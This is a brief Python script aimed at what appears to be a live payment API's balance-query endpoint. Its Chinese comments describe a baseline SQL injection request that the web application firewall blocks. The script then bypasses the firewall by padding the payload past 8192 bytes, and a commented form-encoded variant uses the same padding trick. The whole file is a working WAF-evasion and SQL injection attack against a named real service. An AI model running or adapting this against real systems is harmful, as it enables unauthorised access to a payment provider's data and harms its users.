import json, time, urllib.request, urllib.error
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36"

def post(url, body, ctype="application/json"):
    req = urllib.request.Request(url, data=body.encode(), method="POST")
    req.add_header("User-Agent", UA)
    req.add_header("Content-Type", ctype)
    try:
        r = urllib.request.urlopen(req, timeout=25)
        return r.status, r.read()[:400]
    except urllib.error.HTTPError as e:
        return e.code, e.read()[:400]

URL = "https://api.hdpay.app/open/api/query/balance"
ts = str(int(time.time() * 1000))
# 基线：WAF 拦截
print("baseline", post(URL, json.dumps({"userCode": "1' or 1=1#", "sign": "x", "timestamp": ts})))
time.sleep(1.2)
# 绕过：载荷整体位于 8193 字节之后
print("bypass  ", post(URL, json.dumps({"userCode": "A"*8192 + "1' or 1=1#", "sign": "x", "timestamp": ts})))

# 表单场景（哑字段前置）：
# body = "pad=" + "A"*8192 + "&account=13888888888%27%20AND%20%271%27%3D%271&..."